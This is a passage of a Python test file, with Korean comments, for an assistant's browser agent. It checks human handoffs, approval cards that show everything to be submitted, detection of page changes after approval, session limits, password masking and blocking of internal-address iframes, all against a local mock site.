    c.post(f"/api/live/{live}/input", json={"type": "key", "key": "Enter"})
    wait_for(lambda: mocksite.STATE["sessions"])
    assert c.post(f"/api/handoffs/{h['id']}/done").json()["resumed"]
    msg = wait_for(lambda: db.one("select * from messages where thread_id=:t and role='event'", t=tid))
    assert "분필 12색 세트" in msg["content"] and "분필 12색 세트" in d.seen[0] and "내 주문 내역 알려 줘" in json.dumps(d.seen_inputs[0], ensure_ascii=False)
    assert "취소" not in json.dumps(d.seen_inputs[0], ensure_ascii=False)      # 이어서 한 일은 이 카드를 낳은 부탁이지, 그 뒤에 하신 말이 아니다
    assert CANARY not in everything_stored() and CANARY not in json.dumps(d.seen_inputs, ensure_ascii=False)


# ---------------------------------------------------------------- 코드 리뷰에서 나온 것

def test_done_pressed_twice_resumes_the_work_only_once(base):
    sitelogins.save("mock", "te", seal("mock", mocksite.ACCOUNT["id"], CANARY))
    mocksite.STATE["challenge"] = True
    d = drive([lambda _s: (time.sleep(1.5), ("done", {"answer": "주문 내역이에요: 분필 12색 세트 8,900원", "found": True}))[1]])      # 모델이 답하는 데 시간이 걸린다
    tid = new_thread()
    out, _run = webagent.start(tid, "주문 내역을 읽어 온다", f"{base}/demo/site/my/orders", "mock")
    hid = out["card"]["handoff_id"]
    _solve_as_teacher(websession.get(out["card"]["live"]))
    first, second = webagent.human_done(hid), webagent.human_done(hid)      # 선생님이 '다 했어요'를 두 번 눌렀다
    assert first["resumed"] and not second["resumed"]
    wait_for(lambda: db.one("select 1 x from messages where thread_id=:t and role='event'", t=tid))
    time.sleep(2)
    assert db.one("select count(*) c from messages where thread_id=:t and role='event'", t=tid)["c"] == 1 and len(d.seen) == 1


def test_screen_reached_by_an_approved_submit_is_a_fresh_screen(base):
    """승인된 제출로 넘어간 화면은 비서가 아직 손대지 않은 화면이다. 그 화면이 스스로 보내는 요청을 끊으면, 모델이 제출이 막혔다고 여겨 같은 것을 다시 보내려 한다."""
    assert entrust()["status"] == "ok"
    drive([
        lambda s: ("type", {"n": num(s, '입력칸 "제목"'), "text": "안내"}),
        lambda s: ("request_submit", {"n": num(s, '버튼 "등록"'), "kind": "post"}),
    ])
    out, _run = webagent.start(new_thread(), "글을 올린다", f"{base}/demo/site/board/write", "mock")
    args = db.one("select args from approvals where id=:i", i=out["approval"]["id"])["args"]
    sess = websession.get(args["session"])
    assert sess.call(lambda s: s.do_submit(args["mark"], args["fingerprint"]))["status"] == "ok"
    assert sess.call(lambda s: s.page.url) == f"{base}/demo/site/board"
    assert sess.call(lambda s: s.page.evaluate("fetch('/demo/site/like', {method: 'POST', body: 'x=1'}).then(() => 'sent', () => 'blocked')")) == "sent"
    assert not sess.call(lambda s: s.take_blocked())[0]


def test_a_full_house_does_not_close_a_browser_that_is_working(base, monkeypatch):
    monkeypatch.setattr(websession, "MAX_SESSIONS", 1)
    working = websession.open_session(new_thread())      # 누군가의 일을 하는 중인 브라우저
    with pytest.raises(websession.Busy):
        websession.open_session(new_thread())
    assert working.call(lambda s: s.goto(f"{base}/demo/site/")) is None      # 그대로 살아 있다
    out, _run = webagent.start(new_thread(), "가격을 본다", f"{base}/demo/site/")
    assert out["kind"] == "failed" and "더 띄울 수 없어요" in out["message"]
    working.close()
    wait_for(lambda: websession.get(working.id) is None)
    websession.open_session(new_thread()).close()      # 자리가 나면 다시 띄울 수 있다


def test_trying_to_log_in_again_or_closing_the_viewer_frees_the_waiting_browser(base):
    first = entrust(challenge=True)["live"]
    second = webagent.connect("mock")["live"]      # 추가 확인 화면을 닫고 '로그인해 보기'를 다시 눌렀다
    assert second != first
    wait_for(lambda: websession.get(first) is None)      # 앞의 브라우저는 닫혔다(자리를 차지하지 않는다)
    c = TestClient(main.app)
    assert c.delete(f"/api/live/{second}").json()["ok"]      # 추가 확인 화면을 닫았다
    wait_for(lambda: websession.get(second) is None)
    # 대화에서 하던 일의 브라우저는 화면을 닫아도 그대로 기다린다(넘기기 카드에서 다시 열 수 있어야 한다)
    drive([lambda s: ("ask_human", {"reason": "직접 봐 주세요."})])
    out, _run = webagent.start(new_thread(), "본다", f"{base}/demo/site/")
    live = out["card"]["live"]
    assert c.delete(f"/api/live/{live}").json()["ok"]
    time.sleep(0.5)
    assert websession.get(live) is not None


def test_new_window_opened_by_the_teacher_is_brought_into_the_view(base):
    tid = new_thread()
    d = drive([lambda s: ("ask_human", {"reason": "직접 봐 주세요."}), say("게시판을 봤어요")])
    out, _run = webagent.start(tid, "게시판을 본다", f"{base}/demo/site/newtab")
    sess = websession.get(out["card"]["live"])
    box = sess.call(lambda s: s.page.locator("#pop").bounding_box())
    sess.call(lambda s: s.human_input({"type": "click", "x": box["x"] + 10, "y": box["y"] + 10}))      # 새 창으로 열리는 링크를 누르셨다
    wait_for(lambda: (sess.call(lambda s: s.frame_jpeg()), sess.call(lambda s: s.page.url) == f"{base}/demo/site/board")[1])      # 보여 드리는 창이 그 화면으로 바뀐다
    assert len(sess.call(lambda s: s.page.context.pages)) == 1 and sess._popup is None
    webagent.human_done(out["card"]["handoff_id"])
    wait_for(lambda: db.one("select 1 x from messages where thread_id=:t and role='event'", t=tid))
    assert "교무회의" in d.seen[1]      # 선생님이 연 그 화면에서 이어 갔다


def test_approval_card_shows_everything_that_will_be_sent(base):
    assert entrust()["status"] == "ok"
    body = "가" * 4990 + "끝에 숨은 문장"      # 긴 글의 끝도 카드에 보여야 한다
    drive([
        lambda s: ("type", {"n": num(s, '입력칸 "내용"'), "text": body}),
        lambda s: ("request_submit", {"n": num(s, '버튼 "등록"'), "kind": "post"}),
    ])
    out, _run = webagent.start(new_thread(), "글을 올린다", f"{base}/demo/site/board/write", "mock")
    assert dict(out["approval"]["rows"])["내용"] == body
    # 승인한 뒤에 글의 끝이 달라져도 알아챈다
    args = db.one("select args from approvals where id=:i", i=out["approval"]["id"])["args"]
    sess = websession.get(args["session"])
    sess.call(lambda s: s.page.fill("textarea[name=body]", body[:-1] + "!"))
    assert "달라졌어요" in sess.call(lambda s: s.do_submit(args["mark"], args["fingerprint"]))["message"]
    assert len(mocksite.STATE["posts"]) == 1


def test_content_too_long_to_show_is_not_sent_for_approval(base):
    assert entrust()["status"] == "ok"
    d = drive([
        lambda s: ("type", {"n": num(s, '입력칸 "내용"'), "text": "가" * (websession.SUBMIT_MAX_VALUE + 1)}),
        lambda s: ("request_submit", {"n": num(s, '버튼 "등록"'), "kind": "post"}),
        say("너무 길어서 올리지 못했어요", False),
    ])
    out, _run = webagent.start(new_thread(), "글을 올린다", f"{base}/demo/site/board/write", "mock")
    assert out["kind"] == "done" and "다 보여 드릴 수 없다" in d.seen[2]
    assert db.one("select count(*) c from approvals")["c"] == 0 and len(mocksite.STATE["posts"]) == 1


def test_inner_frame_that_lands_on_an_internal_address_is_not_read(base, monkeypatch):
    """밖에 연 서버에서: 안쪽 화면(iframe)이 서버의 돌려보내기로 이 컴퓨터나 내부망의 주소에 닿으면 그 글을 읽지 않는다."""
    inner = base.replace("127.0.0.1", "localhost")
    mocksite.STATE["hop"] = f"{inner}/demo/site/board"
    sess = websession.open_session(new_thread())
    assert sess.call(lambda s: (s.goto(f"{base}/demo/site/framed"), s.page.wait_for_timeout(500), s.observe())[2])["text"].count("교무회의") == 1      # 평소에는 안쪽 화면도 읽는다
    sess.close()
    monkeypatch.setattr(type(websession.settings), "public", property(lambda _self: True))
    sess = websession.open_session(new_thread())
    sess._hosts = {"127.0.0.1": True, "localhost": False}      # 이 시험에서는 localhost 를 내부 주소로 친다
    obs = sess.call(lambda s: (s.goto(f"{base}/demo/site/framed"), s.page.wait_for_timeout(500), s.observe())[2])
    assert "바깥 화면의 글" in obs["text"] and "교무회의" not in obs["text"]
    assert sess.call(lambda s: s.click(text="11월 교무회의 안내")) is not None      # 그 안쪽 화면의 것을 글자로 골라 누를 수도 없다


def test_a_malformed_tool_call_does_not_end_the_whole_task(base):
    d = drive([
        lambda s: ("type", {"text": "분필"}),                      # 번호를 빼먹었다
        lambda s: ("select", {"n": "첫째", "option": "x"}),        # 번호 자리에 글자를 넣었다
        lambda s: ("request_submit", {"n": "등록", "kind": "post"}),
        lambda s: ("click", {"n": "게시판"}),                      # 번호 자리에 넣은 글자로 찾아 누른다
        say("게시판을 봤어요"),
    ])
    out, _run = webagent.start(new_thread(), "게시판을 본다", f"{base}/demo/site/")
    assert out["kind"] == "done" and out["answer"] == "게시판을 봤어요"
    assert "번호(숫자)" in d.seen[1] and "번호(숫자)" in d.seen[2] and "지금 화면에 없다" in d.seen[3] and "교무회의" in d.seen[4]


# ---------------------------------------------------------------- 두 번째 코드 리뷰에서 나온 것

def test_a_slow_browser_is_not_reported_as_closed_to_the_viewer(base, monkeypatch):
    live = entrust(challenge=True)["live"]
    c = TestClient(main.app)
    assert c.get(f"/api/live/{live}/frame").status_code == 200
    monkeypatch.setattr(websession.WebSession, "frame_jpeg", lambda _s: (_ for _ in ()).throw(TimeoutError()))
    monkeypatch.setattr(websession.WebSession, "live_where", lambda _s: (_ for _ in ()).throw(TimeoutError()))
    assert c.get(f"/api/live/{live}/frame").status_code == 503      # 늦는 것은 닫힌 것(404)이 아니다. 화면은 다시 물어본다
    assert c.get(f"/api/live/{live}").status_code == 503


def test_the_viewer_shows_the_browser_only_while_the_teacher_drives_and_does_not_keep_it_alive(base):
    sess = websession.open_session(new_thread())      # 비서가 일하는 중인 브라우저
    sess.call(lambda s: s.goto(f"{base}/demo/site/board"))
    c = TestClient(main.app)
    assert c.get(f"/api/live/{sess.id}/frame").status_code == 409 and c.get(f"/api/live/{sess.id}").json()["url"] == ""
    sess.call(lambda s: s.begin_human())
    sess.last_used = 1.0
    assert c.get(f"/api/live/{sess.id}/frame").status_code == 200 and c.get(f"/api/live/{sess.id}").json()["url"].endswith("/board")
    assert sess.last_used == 1.0      # 화면을 보여 주는 것만으로는 '쓰고 있다'로 치지 않는다(열어 둔 채 자리를 비워도 기다리는 시간은 끝난다)


def test_card_for_a_button_outside_a_form_shows_what_was_typed_elsewhere_on_the_screen(base):
    sess = websession.open_session(new_thread())
    sess.call(lambda s: (s.goto(f"{base}/demo/site/spa"), s.page.fill("#body", "본문에 쓴 글"), s.page.fill("[name=passengerName]", "김선생")))
    got = sess.call(lambda s: s.prepare_submit(None, "게시"))
    fields = dict(got["fields"])
    assert fields["본문"] == "본문에 쓴 글" and fields["탑승자"] == "김선생"      # 단추 둘레 밖의 칸도, 이름에 pass 가 든 칸도 보인다
    assert fields["입력한 내용 (안쪽 화면)"] == "안쪽 편집기의 글"                 # 안쪽 화면(iframe)의 편집기에 쓴 글도 보인다
    assert got["screen_cut"] and len(got["screen"]) == 4000
    mark, fp = sess.submit["mark"], sess.submit["fingerprint"]
    sess.call(lambda s: s.page.evaluate("document.getElementById('total').textContent = '합계 9,000,000원'"))      # 카드에 실리지 않은 뒤쪽 글이 달라졌다
    assert "달라졌어요" in sess.call(lambda s: s.do_submit(mark, fp))["message"]
    sess.call(lambda s: s.page.evaluate("document.getElementById('total').textContent = '합계 1,000원'"))
    sess.call(lambda s: s.prepare_submit(None, "게시"))
    mark, fp = sess.submit["mark"], sess.submit["fingerprint"]
    sess.call(lambda s: s.page.frame_locator("#ed").locator("body").evaluate("b => { b.innerText = '바뀐 글' }"))      # 안쪽 편집기의 글이 달라졌다
    assert "달라졌어요" in sess.call(lambda s: s.do_submit(mark, fp))["message"]


def test_leaving_a_screen_with_unsaved_text_is_not_blocked(base):
    d = drive([
        lambda s: ("type", {"n": num(s, '입력칸 "메모"'), "text": "쓰던 글"}),
        lambda s: ("goto", {"url": f"{base}/demo/site/board"}),
        say("게시판을 봤어요"),
    ])
    out, _run = webagent.start(new_thread(), "게시판을 본다", f"{base}/demo/site/guarded")
    assert out["kind"] == "done" and "교무회의" in d.seen[2] and "열지 못했다" not in d.seen[2]


def test_a_submit_that_takes_too_long_is_reported_as_uncertain_not_failed(base, monkeypatch):
    assert entrust()["status"] == "ok"
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "order"})])
    out, _run = webagent.start(new_thread(), "분필을 주문한다", f"{base}/demo/site/checkout?item=1", "mock")
    row = db.one("select * from approvals where id=:i", i=out["approval"]["id"])
    monkeypatch.setattr(websession.WebSession, "do_submit", lambda _s, _m, _f: (_ for _ in ()).throw(TimeoutError()))
    res = gateway.execute_approved(gateway.claim_approval(row["id"]))
    assert res["status"] == "uncertain" and "사이트에서 먼저 확인" in res["message"]      # 눌렀을 수 있으니, 다시 시키기 전에 확인하시라고 알린다
    wait_for(lambda: websession.get(row["args"]["session"]) is None)                  # 자리를 붙들고 있지 않는다


def test_one_teacher_cannot_hold_every_browser(base):
    drive([lambda s: ("ask_human", {"reason": "직접 봐 주세요."})] * 3)
    lives = []
    for _ in range(3):      # 넘기기 카드를 두고 같은 일을 거듭 시켰다
        out, _run = webagent.start(new_thread(), "본다", f"{base}/demo/site/")
        assert out["kind"] == "human"
        lives.append(out["card"]["live"])
    wait_for(lambda: websession.get(lives[0]) is None)      # 가장 오래 기다리던 브라우저를 닫고 새로 띄웠다
    assert websession.get(lives[1]) is not None and websession.get(lives[2]) is not None
    with db.acting_as("someone-else"):      # 다른 선생님이 쓸 자리가 하나 남아 있다
        websession.open_session(None).close()


def test_connect_done_only_takes_the_browser_opened_for_connecting(base):
    sitelogins.save("mock", "te", seal("mock", mocksite.ACCOUNT["id"], CANARY))
    mocksite.STATE["challenge"] = True
    drive([say("주문 내역이에요")])
    out, _run = webagent.start(new_thread(), "주문 내역을 읽어 온다", f"{base}/demo/site/my/orders", "mock")      # 대화에서 하던 일이 추가 확인에서 멈췄다
    live = out["card"]["live"]
    _solve_as_teacher(websession.get(live))
    assert webagent.connect_done("mock", live)["status"] == "gone"      # 설정 화면의 길로는 이 브라우저를 닫지 못한다
    time.sleep(0.5)
    assert websession.get(live) is not None and websession.get(live).run is not None


def test_decided_web_submit_card_in_old_chat_shows_its_real_status(base):
    from app import segments

    assert entrust()["status"] == "ok"
    tid = new_thread()
    drive([lambda s: ("request_submit", {"text": "결제하기", "kind": "order"})])
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, call_id="c1"), "web_agent", {"task": "분필을 주문한다", "site": "mock", "start_url": f"{base}/demo/site/checkout?item=1"})
    aid = ui["card"]["approval"]["id"]
    db.q("insert into messages (thread_id, role, content, meta) values (:t,'assistant','확인해 주세요', cast(:m as jsonb))", t=tid,
         m=db.jsonb({"tools": [{"type": "tool", "name": "web_agent", "status": "ok", "card": ui["card"]}]}))
    assert TestClient(main.app).post(f"/api/approvals/{aid}/reject").json()["ok"]
    db.q("delete from messages where thread_id=:t and role='event'", t=tid)      # 결과를 알린 줄은 더 뒤쪽 쪽에 있어 이번에 함께 읽히지 않았다고 친다
    got = segments.timeline()
    assert [a["status"] for a in got["refs"]["approvals"] if a["id"] == aid] == ["rejected"]      # 화면은 대화에 적어 둔 옛 모습이 아니라 지금 상태로 그린다


# ---------------------------------------------------------------- 배포한 서버를 직접 써 보며 찾은 것, 세 번째 코드 리뷰에서 고른 것

def test_card_screen_text_leaves_out_field_names_and_button_labels(base):
    """확인 카드의 '화면에 적힌 내용'에는 주문할 물건·가격·주소 같은 글만 싣는다. 칸 이름과 단추 글자까지 실으면 카드가 길어져 정작 볼 것이 묻힌다."""
    assert entrust()["status"] == "ok"
    sess = websession.open_session(new_thread(), site=loginbox.site("mock"), state=sitelogins.load_session("mock"))
    got = sess.call(lambda s: (s.goto(f"{base}/demo/site/checkout?item=1"), s.prepare_submit(None, "결제하기"))[1])
    assert "8,900원" in got["screen"] and mocksite.ADDRESS in got["screen"]
    assert "결제하기" not in got["screen"] and "배송 메모" not in got["screen"]
    got = sess.call(lambda s: (s.goto(f"{base}/demo/site/board/write"), s.page.fill("[name=title]", "안내"), s.prepare_submit(None, "등록"))[2])
    assert got["screen"] == "" and dict(got["fields"])["제목"] == "안내"      # 칸 이름과 단추뿐인 화면이면 실을 글이 없다
    rows = dict(gateway.REGISTRY["web_submit"].rows({"where": "x", "title": "y", "button": "결제", "fields": [], "screen": "9,900원"}))
    assert rows["화면에 적힌 내용"] == "9,900원"                              # 짧아도 남은 글은 싣는다(금액 한 줄일 수 있다)


def test_finding_by_text_twice_does_not_press_the_earlier_match(base):
    sess = websession.open_session(new_thread())
    sess.call(lambda s: (s.goto(f"{base}/demo/site/"), s._target(None, "게시판")))      # 글자로 한 번 찾기만 했다(누르지 않았다)
    assert sess.call(lambda s: (s.click(text="내 주문 내역"), s.page.url)[1]).split("?")[0].endswith(("/my/orders", "/login"))      # 다음에 고른 것을 누른다. 앞서 찾은 '게시판'이 아니다


def test_view_is_told_when_the_focused_box_is_a_password_box(base):
    mocksite.STATE["challenge"] = False
    drive([lambda s: ("ask_human", {"reason": "직접 로그인해 주세요."})])
    out, _run = webagent.start(new_thread(), "주문 내역을 본다", f"{base}/demo/site/my/orders")
    live = out["card"]["live"]
    sess, c = websession.get(live), TestClient(main.app)

    def tap(sel: str) -> dict:
        box = sess.call(lambda s: s.page.locator(sel).bounding_box())
        return c.post(f"/api/live/{live}/input", json={"type": "click", "x": box["x"] + 10, "y": box["y"] + 10}).json()

    assert tap("#pw") == {"ok": True, "secret": True} and c.get(f"/api/live/{live}").json()["secret"]      # 화면은 넣는 글자를 가린다
    assert tap("#id") == {"ok": True, "secret": False}


def test_handoff_remembers_the_request_that_caused_it(base):
    from app import tools

    mocksite.STATE["challenge"] = False
    tid = new_thread()
    db.q("insert into messages (thread_id, role, content, created_at) values (:t,'user','내 주문 내역 알려 줘', now() + interval '1 day')", t=tid)      # 시연용 시계를 하루 앞으로 돌려 둔 대화
    card = tools._handoff(gateway.Ctx(thread_id=tid), f"{base}/demo/site/my/orders", "로그인이 필요한 페이지예요")
    db.q("insert into messages (thread_id, role, content, created_at) values (:t,'user','그 주문은 취소해 줘', now() + interval '1 day')", t=tid)
    d = drive([say("주문은 한 건이에요")])
    assert webagent.open_handoff(card["handoff_id"])["status"] == "ok"
    h = db.one("select task, live_session from handoffs where id=:i", i=card["handoff_id"])
    assert h["task"] == "내 주문 내역 알려 줘" and websession.get(h["live_session"]).run.task == "내 주문 내역 알려 줘"
    assert not d.seen


def test_done_after_the_browser_closed_says_so_instead_of_failing(base):
    tid = new_thread()
    drive([lambda s: ("ask_human", {"reason": "직접 봐 주세요."})])
    out, _run = webagent.start(tid, "본다", f"{base}/demo/site/")
    websession.get(out["card"]["live"]).close()      # 누르시기 직전에 브라우저가 닫혔다
    assert webagent.human_done(out["card"]["handoff_id"]) == {"ok": True, "resumed": False}
    msg = db.one("select meta from messages where thread_id=:t and role='event'", t=tid)
    assert "브라우저가 닫혀서" in msg["meta"]["headline"]


def test_work_started_from_a_card_that_then_pauses_is_not_reported_as_finished(base):
    from app import workflows

    tid = new_thread(tainted=True)
    out, ui = gateway.call(gateway.Ctx(thread_id=tid, tainted=True, call_id="c1"), "web_agent", {"task": "가격을 본다", "start_url": f"{base}/demo/site/"})
    drive([lambda s: ("ask_human", {"reason": "직접 봐 주세요."})])
    row = gateway.claim_approval(ui["approval"]["id"])
    res = gateway.execute_approved(row)
    workflows._report_approval(row, res)
    lines = [m["meta"] for m in db.q("select meta from messages where thread_id=:t and role='event' order by id", t=tid)]
    assert [m["kind"] for m in lines] == ["web_report", "approval_done"]
    assert "시작했어요" in lines[1]["done_text"] and "해 봤어요" not in lines[1]["done_text"]      # 넘기기 카드에서 멈췄는데 해 봤다고 하지 않는다
